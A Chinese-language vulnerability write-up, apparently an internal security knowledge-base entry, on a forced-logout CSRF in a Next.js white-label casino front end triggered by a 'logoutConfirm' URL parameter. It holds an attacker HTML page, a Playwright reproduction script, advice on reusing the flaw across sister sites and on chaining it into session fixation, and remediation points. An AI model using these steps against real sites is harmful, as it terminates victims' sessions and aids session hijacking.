# bitcasino 白标站（Next.js）?logoutConfirm → 强制登出（登录 CSRF / 会话终止）

> 归类：auth-bypass（csrf-logout / forced-logout / session-termination）
> 严重度：low（单独利用只造成会话终止）；实际价值在**为会话固定链清障**，见第 7 节。

## 1. 一句话

站点前端组件 `ProfileLogoutListener` 在挂载时读取 `new URLSearchParams(location.search)`，只要查到 `logoutConfirm` 参数，就在 500ms 后 `history.replaceState` 去掉参数并调用 `logout()`。`useLogout` 走的是 **Next.js Server Action**（`POST /zh?logoutConfirm` + `next-action` 头），因此服务端真实注销会话，并把 `token` cookie 的 host 副本与探测到的 `.domain` 副本一并删除。任何第三方页面只需 `window.open('https://<host>/zh?logoutConfirm')` 加一次用户点击，即可把已登录受害者强制登出。

## 2. 入口

```
https://<host>/zh?logoutConfirm
```

- 静态定位：同源部署 chunk（`/_next/static/chunks/*.js`），模块 `6261545`（`ProfileLogoutListener`）。
- 关键逻辑（还原后）：

```js
// ProfileLogoutListener (chunk module 6261545)
useEffect(() => {
  const q = new URLSearchParams(location.search);
  if (q.has('logoutConfirm')) {
    setTimeout(() => {
      history.replaceState({}, '', location.pathname);   // 先清掉参数，避免刷新重复登出
      logout();                                          // -> useLogout()
    }, 500);
  }
}, []);

// useLogout / removeCookie('token')：host 与探测到的 .domain 副本都删
```

- 服务端动作：`POST https://<host>/zh?logoutConfirm`，请求头 `next-action: 005fa2d669c6c58329935a8586b6bc5…`（Next Server Action id）。

## 3. 前置条件

1. 受害者在同源码白标站已登录，浏览器存在**非 HttpOnly** 的 `token` cookie（典型 `domain=.bitcasino9.io, path=/, SameSite=Lax`）。
2. 验证者控制任意 HTTP 页面，诱导受害者点一次按钮（`window.open` 需要 user activation）。
3. 验证机需能过 Cloudflare —— 用真实 Chrome（本次 Chromium 157）+ 环境代理；curl 直连会 TLS EOF/403，不能用来判否。

## 4. 最小复现（Playwright / python3）

敌意页 `attacker.html`：

```html
<!doctype html>
<meta charset="utf-8">
<button id="go">go</button>
<script>
  document.getElementById('go').onclick = () => {
    window.open('https://<host>/zh?logoutConfirm', 'victim');
  };
</script>
```

验证脚本骨架：

```python
from playwright.sync_api import sync_playwright
import time

HOST = "bitcasino9.io"
VICTIM_JWT = "<受害者 JWT>"          # 测试环境里用自己可控的号

with sync_playwright() as p:
    b = p.chromium.launch(channel="chrome", headless=False,
                          args=["--no-sandbox", "--ignore-certificate-errors"])
    ctx = b.new_context(proxy={"server": "<平台代理>"})
    ctx.add_cookies([{
        "name": "token", "value": VICTIM_JWT,
        "domain": f".{HOST}", "path": "/",
        "httpOnly": False, "sameSite": "Lax",
    }])

    ctx.on("request", lambda r: print("REQ", r.method, r.url,
                                      r.headers.get("next-action", "")[:32]))

    page = ctx.new_page()
    page.goto("http://127.0.0.1:18289/attacker.html")
    page.click("#go")

    t0 = time.time()
    while time.time() - t0 < 40:
        toks = [c for c in ctx.cookies() if c["name"] == "token"]
        print(f"{time.time()-t0:5.1f}s token cookies={len(toks)} pages={[x.url for x in ctx.pages]}")
        if not toks:
            print("[logout] cleared")
            break
        time.sleep(1)
    b.close()
```

实测清理延迟三档：**3s / 15.1s / 24s**（Server Action 往返 + Cloudflare + 500ms 定时器）。轮询窗口至少给 30s。

## 5. 判据（三条全过才成立）

| # | 观测 | 说明 |
|---|---|---|
| A | `ctx.cookies()` 中 `name=='token'` 变成**空数组** | host-only 与 `.domain` 两枚都被删 |
| B | 弹窗 URL 被站点改写：`https://<host>/zh` 或 `https://<host>/zh/login?logoutConfirm=1` | 说明 `logoutConfirm` 被前端消费 |
| C | 网络侧出现 `POST https://<host>/zh?logoutConfirm`，头 `next-action: 005fa2d6…` | **服务端真的执行了 logoutUser**，不是纯客户端删 cookie |

C 是区分"真登出"和"前端自己删 cookie"的唯一硬证据，不要省。

## 6. 失败常见原因

| 现象 | 原因 |
|---|---|
| cookie 一直在 | 没有真实点击（弹窗被拦）→ `window.open` 返回 null，参数根本没被访问 |
| 5s 内没清就判失败 | 实测 3–24s 波动，轮询窗口太短 |
| 页面 403 / 一直 Cloudflare 挑战 | 用 curl 或裸 requests；必须真实 Chrome + 代理 |
| cookie 清了但没有 `POST …?logoutConfirm` | 那是前端 `document.cookie` 过期/别的脚本清的，本条不成立，别硬报 |
| 打开后未跳 login | 该站不是同源码版本（例如已改过 logout 流程），换站前先比 chunk 里有无 `logoutConfirm` 字面量 |
| https 页面连 `http://127.0.0.1` 失败 | mixed-content / local-network-access；加 `--allow-insecure-localhost --ignore-certificate-errors` 或用公网 HTTPS |

## 7. 影响边界与真实价值

- 单条影响：**强制登出**（目标用户被踢下线、未保存操作丢失）。属于低危，不要包装成账号接管。
- 真正的复用价值是**清障**：在主站 `token` 同时存在 `domain=.host` 与 host-only 两枚时，服务端/客户端对 "domain 副本优先" 的取值会让后续写入的 host-only token 不生效。先打 `?logoutConfirm` 把两枚一起清掉，再走收银台 `setConfigs` 写 host-only `token`（KB 709 会话固定链），可提高注入命中率。
- 未证明：读/改受害者余额、流水（那是 KB 692/514 的方向）。

## 8. 白标复用

- 同源码站族：`bitcasino.io` / `bitcasino9.io` / `bitcasinovip.io` 等换皮站共用同一份 Next.js 前端与 `ProfileLogoutListener`。
- 逐站确认 2 个点即可：① `https://<host>/zh?logoutConfirm` 打开后是否落到 `/zh/login?logoutConfirm=1`；② `token` cookie 是否被清空。
- 注意路径前缀（`/zh`、`/en` 等 locale）——把 locale 段换成目标站实际使用的即可，组件读的是 `location.search`，与 path 无关。

## 9. 修复要点

- 不用 GET 参数驱动登出：登出改 `POST` + CSRF token（`SameSite=Strict` 会话 cookie）。
- `logoutConfirm` 若必须保留，加一次性服务端 nonce，且不接受跨站发起的空的确认动作。
- 会话 token 迁到 `HttpOnly`，前端不再拥有删除权限；服务端 logout 只认自身 CSRF 校验过的请求。